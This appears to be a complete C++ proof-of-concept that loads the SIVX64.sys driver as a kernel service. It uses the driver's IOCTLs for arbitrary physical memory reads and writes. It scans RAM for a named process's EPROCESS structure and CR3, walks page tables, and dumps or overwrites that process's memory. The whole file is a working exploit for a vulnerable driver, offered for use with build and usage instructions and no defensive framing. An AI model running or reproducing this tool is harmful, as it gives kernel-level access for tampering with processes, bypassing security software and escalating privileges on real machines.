// siv_poc.cpp - SIVX64.sys physical R/W + VA translation POC
// build:
//   cl /nologo /O2 /EHsc siv_poc.cpp /link advapi32.lib psapi.lib
//   g++ -O2 -o siv_poc.exe siv_poc.cpp -lpsapi -ladvapi32
// usage:
//   siv_poc.exe notepad.exe --mods
//   siv_poc.exe notepad.exe 0x7ff6... 64
//   siv_poc.exe notepad.exe 0x7ff6... --write 0x12345678
// drop SIVX64.sys next to the exe, run as admin.

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winsvc.h>
#include <psapi.h>
#include <tlhelp32.h>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <cstdlib>
#include <cwchar>
#include <vector>
#include <string>
#include <algorithm>

#ifdef _MSC_VER
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "psapi.lib")
#endif

enum {
    IO_READ = 0x10,   // buffered: in pa (8), out size (4..0x40000)
    IO_BULK = 0x13,   // neither:  in pa (8), out size (0x400..0xFFFC00)
    IO_RW   = 0x14    // buffered: header + variable-length entries
};

struct Range { uint64_t base, size; };

static uint16_t r16(const void* p) { uint16_t v; memcpy(&v, p, 2); return v; }
static uint32_t r32(const void* p) { uint32_t v; memcpy(&v, p, 4); return v; }
static uint64_t r64(const void* p) { uint64_t v; memcpy(&v, p, 8); return v; }

// cmd 0x14 input, 0x30 bytes header + 0x18 bytes per entry
#pragma pack(push, 1)
struct Rwhdr {
    uint64_t phys;
    uint32_t size;
    uint16_t pad0;
    uint16_t flags;   // 0x2 write, 0x4 readback, 0x8000 read direction
    uint32_t pad1;
    uint16_t count;
    uint8_t  pad2[0x30 - 0x16];
};
struct Rwent {
    uint32_t off;
    uint32_t mask;
    uint32_t val;
    uint32_t old;
    uint32_t now;
    uint32_t pad;
};
#pragma pack(pop)
static_assert(sizeof(Rwhdr) == 0x30, "Rwhdr");
static_assert(sizeof(Rwent) == 0x18, "Rwent");

static bool enable_privilege(const wchar_t* name) {
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok))
        return false;
    LUID luid;
    bool ok = false;
    if (LookupPrivilegeValueW(nullptr, name, &luid)) {
        TOKEN_PRIVILEGES tp = {};
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ok = AdjustTokenPrivileges(tok, FALSE, &tp, sizeof(tp), nullptr, nullptr) != FALSE &&
             GetLastError() == ERROR_SUCCESS;
    }
    CloseHandle(tok);
    return ok;
}

static HANDLE open_device(DWORD* mask_out = nullptr) {
    const wchar_t* paths[] = { L"\\\\.\\SIVDRIVER", L"\\\\.\\SIVX64", L"\\\\.\\SIV" };
    const DWORD masks[] = { GENERIC_READ | GENERIC_WRITE, GENERIC_READ,
                            FILE_READ_ATTRIBUTES, 0 };
    for (auto p : paths) {
        for (DWORD m : masks) {
            HANDLE h = CreateFileW(p, m, FILE_SHARE_READ | FILE_SHARE_WRITE,
                                   nullptr, OPEN_EXISTING, 0, nullptr);
            if (h != INVALID_HANDLE_VALUE) {
                if (mask_out) *mask_out = m;
                return h;
            }
        }
    }
    return INVALID_HANDLE_VALUE;
}

class Siv {
public:
    HANDLE h = INVALID_HANDLE_VALUE;
    DWORD mask = 0;

    bool open() {
        h = open_device(&mask);
        return h != INVALID_HANDLE_VALUE;
    }

    bool read(uint64_t pa, void* out, uint32_t n) {
        uint8_t* p = (uint8_t*)out;
        while (n) {
            uint32_t c = std::min<uint32_t>(n, 0x4000);
            if (c < 4) {
                uint8_t t[4];
                if (!ioctl(IO_READ, &pa, 8, t, 4)) return false;
                memcpy(p, t, c);
            } else {
                if (!ioctl(IO_READ, &pa, 8, p, c)) return false;
            }
            pa += c; p += c; n -= c;
        }
        return true;
    }

    bool read_big(uint64_t pa, void* out, uint32_t n) {
        uint8_t* p = (uint8_t*)out;
        while (n) {
            uint32_t c = std::min<uint32_t>(n, 0x4000);
            if (c < 0x100 || (c & 15)) {
                if (!read(pa, p, c)) return false;
            } else {
                if (!read14(pa, p, c)) return false;
            }
            pa += c; p += c; n -= c;
        }
        return true;
    }

    bool read14(uint64_t pa, void* out, uint32_t size) {
        if (size < 0x100 || size > 0x400000 || (size & 15)) return false;
        uint32_t count = size / 16;
        size_t len = 0x30 + 0x18 * (size_t)count;
        std::vector<uint8_t> in(len), ob(len);
        Rwhdr* hd = (Rwhdr*)in.data();
        hd->phys = pa;
        hd->size = size;
        hd->flags = 0x8000;
        hd->count = (uint16_t)count;
        for (uint32_t i = 0; i < count; ++i) {
            Rwent* e = (Rwent*)(in.data() + 0x30 + 0x18 * i);
            e->off = i * 16;
            e->mask = 4;
        }
        DWORD ret = 0;
        if (!DeviceIoControl(h, IO_RW, in.data(), (DWORD)len,
                             ob.data(), (DWORD)len, &ret, nullptr))
            return false;
        for (uint32_t i = 0; i < count; ++i)
            memcpy((uint8_t*)out + i * 16, ob.data() + 0x30 + 0x18 * i + 8, 16);
        return true;
    }

    bool write32(uint64_t pa, uint32_t v) {
        uint8_t in[0x48] = {}, out[0x48] = {};
        Rwhdr* hd = (Rwhdr*)in;
        hd->phys = pa & ~0xFFFULL;
        hd->size = 0x1000;
        hd->flags = 2;
        hd->count = 1;
        Rwent* e = (Rwent*)(in + 0x30);
        e->off = (uint32_t)(pa & 0xFFF);
        e->val = v;
        return ioctl_ok(IO_RW, in, sizeof(in), out, sizeof(out));
    }

    bool write64(uint64_t pa, uint64_t v) {
        uint32_t off = (uint32_t)(pa & 0xFFF);
        if (off + 8 > 0x1000)
            return write32(pa, (uint32_t)v) && write32(pa + 4, (uint32_t)(v >> 32));
        uint8_t in[0x60] = {}, out[0x60] = {};
        Rwhdr* hd = (Rwhdr*)in;
        hd->phys = pa & ~0xFFFULL;
        hd->size = 0x1000;
        hd->flags = 2;
        hd->count = 2;
        Rwent* e = (Rwent*)(in + 0x30);
        e[0].off = off;
        e[0].val = (uint32_t)v;
        e[1].off = off + 4;
        e[1].val = (uint32_t)(v >> 32);
        return ioctl_ok(IO_RW, in, sizeof(in), out, sizeof(out));
    }

private:
    bool ioctl(DWORD code, void* in, DWORD inlen, void* out, DWORD outlen) {
        DWORD ret = 0;
        return DeviceIoControl(h, code, in, inlen, out, outlen, &ret, nullptr) && ret == outlen;
    }
    bool ioctl_ok(DWORD code, void* in, DWORD inlen, void* out, DWORD outlen) {
        DWORD ret = 0;
        return DeviceIoControl(h, code, in, inlen, out, outlen, &ret, nullptr) != FALSE;
    }
};

static bool ensure_driver() {
    HANDLE h = open_device();
    if (h != INVALID_HANDLE_VALUE) { CloseHandle(h); return true; }

    wchar_t exe[MAX_PATH];
    if (!GetModuleFileNameW(nullptr, exe, MAX_PATH)) return false;
    wchar_t* slash = wcsrchr(exe, L'\\');
    if (!slash) return false;
    slash[1] = 0;
    std::wstring sys = std::wstring(exe) + L"SIVX64.sys";
    if (GetFileAttributesW(sys.c_str()) == INVALID_FILE_ATTRIBUTES) {
        printf("SIVX64.sys not next to exe\n");
        return false;
    }

    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CREATE_SERVICE);
    if (!scm) { printf("OpenSCManager %lu\n", GetLastError()); return false; }
    SC_HANDLE svc = CreateServiceW(scm, L"SIVDRIVER", L"SIVDRIVER",
        SERVICE_START, SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START,
        SERVICE_ERROR_IGNORE, sys.c_str(), nullptr, nullptr, nullptr, nullptr, nullptr);
    if (!svc) {
        DWORD e = GetLastError();
        if (e == ERROR_SERVICE_EXISTS)
            svc = OpenServiceW(scm, L"SIVDRIVER", SERVICE_START);
        if (!svc) {
            printf("CreateService %lu\n", e);
            CloseServiceHandle(scm);
            return false;
        }
    }
    BOOL ok = StartServiceW(svc, 0, nullptr);
    DWORD e = GetLastError();
    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    if (!ok && e != ERROR_SERVICE_ALREADY_RUNNING) {
        printf("StartService %lu\n", e);
        return false;
    }
    return true;
}

// HKLM\HARDWARE\RESOURCEMAP\System Resources\Physical Memory\.Translated
// CM_RESOURCE_LIST, descriptor 0x14 bytes; Type 7 lengths are shifted.
static bool ram_ranges(std::vector<Range>& out) {
    HKEY k;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
            L"HARDWARE\\RESOURCEMAP\\System Resources\\Physical Memory",
            0, KEY_READ, &k) != ERROR_SUCCESS)
        return false;

    DWORD type = 0, len = 0;
    if (RegQueryValueExW(k, L".Translated", nullptr, &type, nullptr, &len) != ERROR_SUCCESS ||
        len < 0x14) {
        RegCloseKey(k);
        return false;
    }
    std::vector<uint8_t> b(len);
    if (RegQueryValueExW(k, L".Translated", nullptr, &type, b.data(), &len) != ERROR_SUCCESS) {
        RegCloseKey(k);
        return false;
    }
    RegCloseKey(k);
    b.resize(len);

    const uint8_t* p = b.data();
    size_t left = b.size();
    if (left < 4) return false;
    uint32_t lists = r32(p); p += 4; left -= 4;

    for (uint32_t i = 0; i < lists && left >= 16; ++i) {
        p += 8; left -= 8;   // InterfaceType, BusNumber
        p += 4; left -= 4;   // Version, Revision
        uint32_t n = r32(p); p += 4; left -= 4;

        for (uint32_t j = 0; j < n && left >= 0x14; ++j) {
            uint8_t t = p[0];
            uint16_t fl = r16(p + 2);
            uint64_t base = r64(p + 4);
            uint32_t raw = r32(p + 0xC);
            uint64_t sz = 0;

            if (t == 3) {
                sz = raw;
            } else if (t == 7) {
                if (fl & 0x0200)      sz = (uint64_t)raw << 8;
                else if (fl & 0x0400) sz = (uint64_t)raw << 16;
                else if (fl & 0x0800) sz = (uint64_t)raw << 32;
            }
            if (sz) out.push_back({ base, sz });

            p += 0x14; left -= 0x14;
        }
    }
    return !out.empty();
}

static uint64_t translate(Siv& d, uint64_t cr3, uint64_t va) {
    uint64_t table = cr3;
    for (int i = 0; i < 3; ++i) {
        uint64_t e = 0;
        uint32_t idx = (uint32_t)((va >> (39 - i * 9)) & 0x1FF);
        if (!d.read(table + idx * 8, &e, 8) || !(e & 1)) return 0;
        if (i == 1 && (e & 0x80))
            return (e & 0x000FFFFFC0000000ULL) | (va & 0x3FFFFFFFULL);
        if (i == 2 && (e & 0x80))
            return (e & 0x000FFFFFFFE00000ULL) | (va & 0x1FFFFFULL);
        table = e & 0x000FFFFFFFFFF000ULL;
    }
    uint64_t e = 0;
    uint32_t idx = (uint32_t)((va >> 12) & 0x1FF);
    if (!d.read(table + idx * 8, &e, 8) || !(e & 1)) return 0;
    return (e & 0x000FFFFFFFFFF000ULL) | (va & 0xFFF);
}

static bool has_name(const uint8_t* w, size_t n, const std::string& name) {
    if (name.empty() || name.size() > 15) return false;
    for (size_t i = 0; i + name.size() <= n; ++i) {
        bool eq = true;
        for (size_t j = 0; j < name.size(); ++j) {
            char a = (char)w[i + j];
            char b = name[j];
            if (a >= 'a' && a <= 'z') a -= 32;
            if (b >= 'a' && b <= 'z') b -= 32;
            if (a != b) { eq = false; break; }
        }
        if (eq && (i + name.size() == n || w[i + name.size()] == 0))
            return true;
    }
    return false;
}

static bool restart_driver(Siv& d) {
    if (d.h != INVALID_HANDLE_VALUE) { CloseHandle(d.h); d.h = INVALID_HANDLE_VALUE; }
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!scm) return false;
    SC_HANDLE svc = OpenServiceW(scm, L"SIVDRIVER",
        SERVICE_STOP | SERVICE_START | SERVICE_QUERY_STATUS);
    if (!svc) { CloseServiceHandle(scm); return false; }

    SERVICE_STATUS st = {};
    ControlService(svc, SERVICE_CONTROL_STOP, &st);
    for (int i = 0; i < 40; ++i) {
        if (!QueryServiceStatus(svc, &st) || st.dwCurrentState == SERVICE_STOPPED) break;
        Sleep(50);
    }
    StartServiceW(svc, 0, nullptr);
    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    Sleep(100);
    return d.open();
}

static uint64_t find_eprocess(Siv& d, const std::string& name,
                              const std::vector<Range>& rs, uint64_t& cr3) {
    uint64_t mods[8] = {};
    LPVOID bases[8] = {};
    DWORD needed = 0;
    if (EnumDeviceDrivers(bases, sizeof(bases), &needed))
        for (int i = 0; i < 8; ++i) mods[i] = (uint64_t)bases[i];

    std::string key = name;
    if (key.size() > 15) key.resize(15);

    std::vector<uint8_t> buf(4u << 20);
    int chunks = 0;
    for (const Range& r : rs) {
        uint64_t end = r.base + r.size;
        for (uint64_t pa = r.base; pa + 0x400 <= end; pa += buf.size()) {
            uint32_t n = (uint32_t)std::min<uint64_t>(buf.size(), end - pa);
            if (n < 0x400) break;
            if (!d.read_big(pa, buf.data(), n)) {
                DWORD e = GetLastError();
                bool rr = restart_driver(d);
                bool ok2 = rr && d.read_big(pa, buf.data(), n);
                static int shown = 0;
                if (shown < 8) {
                    printf("read fail pa=%llx n=%x err=%lu restart=%d retry=%d\n",
                           (unsigned long long)pa, n, e, rr, ok2);
                    shown++;
                }
                if (!ok2) continue;
            }
            if (++chunks % 32 == 0 && !restart_driver(d)) return 0;

            for (uint32_t i = 0; i + 0x10 < n; i += 8) {
                if (memcmp(buf.data() + i, "Proc", 4)) continue;
                uint64_t ep = pa + i + 0x10;
                uint8_t win[0x1000];
                if (!d.read(ep, win, sizeof(win))) continue;
                if (!has_name(win, sizeof(win), key)) continue;

                uint64_t c = 0;
                if (!d.read(ep + 0x28, &c, 8)) continue;
                c &= 0x000FFFFFFFFFF000ULL;
                if (!c) continue;

                bool ok = false;
                for (int k = 0; k < 8 && mods[k]; ++k) {
                    uint64_t p = translate(d, c, mods[k]);
                    if (!p) continue;
                    uint16_t mz = 0;
                    if (d.read(p, &mz, 2) && mz == 0x5A4D) { ok = true; break; }
                }
                if (!ok) continue;
                cr3 = c;
                return ep;
            }
        }
    }
    return 0;
}

static bool read_va(Siv& d, uint64_t cr3, uint64_t va, void* dst, size_t len) {
    uint8_t* o = (uint8_t*)dst;
    while (len) {
        uint64_t pa = translate(d, cr3, va);
        if (!pa) return false;
        size_t n = std::min<size_t>(len, 0x1000 - (size_t)(va & 0xFFF));
        if (!d.read(pa, o, (uint32_t)n)) return false;
        va += n; o += n; len -= n;
    }
    return true;
}

static bool write_dword(Siv& d, uint64_t cr3, uint64_t va, uint32_t v) {
    if (va & 3) return false;
    uint64_t pa = translate(d, cr3, va);
    if (!pa) return false;
    return d.write32(pa, v);
}

static void dump(const uint8_t* b, size_t len, uint64_t va) {
    for (size_t i = 0; i < len; i += 16) {
        printf("%016llx  ", (unsigned long long)(va + i));
        for (size_t j = 0; j < 16; ++j) {
            if (i + j < len) printf("%02x ", b[i + j]);
            else printf("   ");
        }
        printf(" ");
        for (size_t j = 0; j < 16 && i + j < len; ++j) {
            unsigned char c = b[i + j];
            putchar(c >= 32 && c < 127 ? (int)c : '.');
        }
        putchar('\n');
    }
}

static std::wstring widen(const char* s) {
    int n = MultiByteToWideChar(CP_ACP, 0, s, -1, nullptr, 0);
    std::wstring w(n ? n - 1 : 0, 0);
    if (n > 1) MultiByteToWideChar(CP_ACP, 0, s, -1, &w[0], n);
    return w;
}

static bool list_modules(const char* name) {
    std::wstring wname = widen(name);
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return false;
    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    DWORD pid = 0;
    if (Process32FirstW(snap, &pe)) {
        do {
            if (!_wcsicmp(pe.szExeFile, wname.c_str())) { pid = pe.th32ProcessID; break; }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    if (!pid) return false;

    HANDLE p = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, pid);
    if (!p) return false;
    HMODULE mods[256];
    DWORD need = 0;
    if (!EnumProcessModules(p, mods, sizeof(mods), &need)) {
        CloseHandle(p);
        return false;
    }
    DWORD count = need / sizeof(HMODULE);
    for (DWORD i = 0; i < count && i < 256; ++i) {
        wchar_t path[MAX_PATH] = {};
        GetModuleFileNameExW(p, mods[i], path, MAX_PATH);
        printf("%p  %ls\n", (void*)mods[i], path);
    }
    CloseHandle(p);
    return true;
}

static void diag(Siv& d) {
    DWORD ret = 0;
    uint64_t pa = 0x441000;
    uint32_t v = 0;
    BOOL ok = DeviceIoControl(d.h, IO_READ, &pa, 8, &v, 4, &ret, nullptr);
    printf("0x10 4B @441000 ok=%d err=%lu v=%08x ret=%lu\n", ok, GetLastError(), v, ret);

    uint8_t buf[0x1000] = {};
    ok = DeviceIoControl(d.h, IO_BULK, &pa, 8, buf, sizeof(buf), &ret, nullptr);
    printf("0x13 4K @441000 ok=%d err=%lu ret=%lu first=%02x %02x %02x %02x\n",
           ok, GetLastError(), ret, buf[0], buf[1], buf[2], buf[3]);

    std::vector<uint8_t> big(4u << 20);
    pa = 0x100000;
    ok = DeviceIoControl(d.h, IO_BULK, &pa, 8, big.data(), (DWORD)big.size(), &ret, nullptr);
    printf("0x13 4M @100000 ok=%d err=%lu ret=%lu first=%02x %02x %02x %02x\n",
           ok, GetLastError(), ret, big[0], big[1], big[2], big[3]);

    for (uint32_t sz : { 0x1000u, 0x2000u, 0x4000u, 0x10000u, 0x40000u, 0x100000u }) {
        std::vector<uint8_t> b(sz);
        pa = 0x100000;
        ok = DeviceIoControl(d.h, IO_READ, &pa, 8, b.data(), sz, &ret, nullptr);
        printf("0x10 %6x @100000 ok=%d err=%lu ret=%lu\n", sz, ok, GetLastError(), ret);
        ok = DeviceIoControl(d.h, IO_BULK, &pa, 8, b.data(), sz, &ret, nullptr);
        printf("0x13 %6x @100000 ok=%d err=%lu ret=%lu\n", sz, ok, GetLastError(), ret);
    }

    std::vector<Range> rs;
    if (ram_ranges(rs)) {
        printf("ranges %zu\n", rs.size());
        for (size_t i = 0; i < rs.size() && i < 8; ++i)
            printf("  %llx + %llx\n", (unsigned long long)rs[i].base, (unsigned long long)rs[i].size);
    } else {
        printf("ranges failed\n");
    }
}

static void bulk_test(Siv& d) {
    std::vector<uint8_t> a(0x40000), b(0x40000), first(0x40000);
    for (uint32_t sz : { 0x4000u, 0x10000u, 0x40000u }) {
        int ok_a = 0, ok_b = 0;
        for (int i = 0; i < 20; ++i) {
            if (d.read14(0x441000, a.data(), sz) && a[0] == 'M' && a[1] == 'Z')
                ok_a++;
        }
        if (d.read14(0x100000, first.data(), sz)) {
            for (int i = 0; i < 20; ++i) {
                if (d.read14(0x100000, b.data(), sz) &&
                    memcmp(first.data(), b.data(), 16) == 0)
                    ok_b++;
            }
        }
        printf("bulk14 %6x A(MZ)=%d/20 B(stable)=%d/20\n", sz, ok_a, ok_b);
    }
}

static void scan_debug(Siv& d, const std::vector<Range>& rs, const std::string& name) {
    std::vector<uint8_t> buf(4u << 20);
    int tags = 0, matches = 0, reads = 0, fails = 0, chunks = 0;
    std::string key = name;
    if (key.size() > 15) key.resize(15);

    for (const Range& r : rs) {
        uint64_t end = r.base + r.size;
        for (uint64_t pa = r.base; pa + 0x400 <= end; pa += buf.size()) {
            uint32_t n = (uint32_t)std::min<uint64_t>(buf.size(), end - pa);
            if (n < 0x400) break;
            reads++;
            if (!d.read_big(pa, buf.data(), n)) { fails++; continue; }
            if (++chunks % 32 == 0) restart_driver(d);
            for (uint32_t i = 0; i + 0x10 < n; i += 8) {
                if (memcmp(buf.data() + i, "Proc", 4)) continue;
                tags++;
                uint64_t ep = pa + i + 0x10;
                uint8_t win[0x1000];
                if (!d.read(ep, win, sizeof(win))) continue;
                bool m = has_name(win, sizeof(win), key);
                if (m) matches++;
                if (tags <= 10 || m) {
                    char s[17] = {};
                    memcpy(s, win + 0x5A8, 16);
                    uint64_t c = 0;
                    d.read(ep + 0x28, &c, 8);
                    printf("tag=%llx ep=%llx match=%d cr3=%llx name=%.15s\n",
                           (unsigned long long)(pa + i), (unsigned long long)ep, m,
                           (unsigned long long)c, s);
                }
                if (tags > 5000) break;
            }
            if (tags > 5000) break;
        }
        if (tags > 5000) break;
    }
    printf("reads=%d fails=%d tags=%d matches=%d\n", reads, fails, tags, matches);
}

static void usage(const char* exe) {
    printf("usage: %s <process.exe> --mods\n", exe);
    printf("       %s <process.exe> <hex-va> [len]\n", exe);
    printf("       %s <process.exe> <hex-va> --write <hex-dword>\n", exe);
}

int main(int argc, char** argv) {
    if (argc >= 2 && !_stricmp(argv[1], "--bulk")) {
        enable_privilege(L"SeLoadDriverPrivilege");
        if (!ensure_driver()) return 1;
        Siv d;
        if (!d.open()) { printf("open SIVDRIVER %lu\n", GetLastError()); return 1; }
        printf("open mask %08lx\n", d.mask);
        bulk_test(d);
        return 0;
    }
    if (argc >= 2 && !_stricmp(argv[1], "--diag")) {
        enable_privilege(L"SeLoadDriverPrivilege");
        if (!ensure_driver()) return 1;
        Siv d;
        if (!d.open()) { printf("open SIVDRIVER %lu\n", GetLastError()); return 1; }
        printf("open mask %08lx\n", d.mask);
        diag(d);
        return 0;
    }
    if (argc < 3) { usage(argv[0]); return 1; }

    std::string pname = argv[1];
    size_t slash = pname.find_last_of("\\/");
    if (slash != std::string::npos) pname = pname.substr(slash + 1);
    const char* proc = pname.c_str();
    if (!_stricmp(argv[2], "--mods")) {
        list_modules(proc);
        return 0;
    }
    if (!_stricmp(argv[2], "--scan")) {
        enable_privilege(L"SeLoadDriverPrivilege");
        if (!ensure_driver()) return 1;
        Siv d;
        if (!d.open()) { printf("open SIVDRIVER %lu\n", GetLastError()); return 1; }
        std::vector<Range> rs;
        if (!ram_ranges(rs)) { printf("ram ranges failed\n"); return 1; }
        scan_debug(d, rs, proc);
        return 0;
    }
    if (!_stricmp(argv[2], "--diag")) {
        enable_privilege(L"SeLoadDriverPrivilege");
        if (!ensure_driver()) return 1;
        Siv d;
        if (!d.open()) { printf("open SIVDRIVER %lu\n", GetLastError()); return 1; }
        printf("open mask %08lx\n", d.mask);
        diag(d);
        return 0;
    }

    uint64_t va = strtoull(argv[2], nullptr, 16);
    bool wr = false;
    uint32_t wv = 0;
    size_t len = 64;
    if (argc >= 4 && !_stricmp(argv[3], "--write")) {
        if (argc < 5) { usage(argv[0]); return 1; }
        wr = true;
        wv = (uint32_t)strtoul(argv[4], nullptr, 16);
    } else if (argc >= 4) {
        len = (size_t)strtoul(argv[3], nullptr, 0);
        if (len > 0x10000) len = 0x10000;
    }

    if (!enable_privilege(L"SeLoadDriverPrivilege"))
        printf("SeLoadDriverPrivilege not enabled (%lu)\n", GetLastError());
    if (!ensure_driver()) return 1;
    Siv d;
    if (!d.open()) { printf("open SIVDRIVER %lu\n", GetLastError()); return 1; }
    printf("open mask %08lx\n", d.mask);

    std::vector<Range> rs;
    if (!ram_ranges(rs)) { printf("ram ranges failed\n"); return 1; }

    uint64_t cr3 = 0;
    uint64_t ep = find_eprocess(d, proc, rs, cr3);
    if (!ep) { printf("%s not found\n", proc); return 1; }

    printf("eprocess  %llx\ncr3       %llx\n", (unsigned long long)ep, (unsigned long long)cr3);

    if (wr) {
        uint32_t old = 0;
        uint64_t pa = translate(d, cr3, va);
        if (!pa) { printf("va %llx not mapped\n", (unsigned long long)va); return 1; }
        read_va(d, cr3, va, &old, 4);
        if (!write_dword(d, cr3, va, wv)) { printf("write failed\n"); return 1; }
        printf("%llx: %08x -> %08x\n", (unsigned long long)va, old, wv);
        return 0;
    }

    std::vector<uint8_t> b(len);
    if (!read_va(d, cr3, va, b.data(), len)) {
        printf("read failed at %llx\n", (unsigned long long)va);
        return 1;
    }
    dump(b.data(), len, va);
    return 0;
}
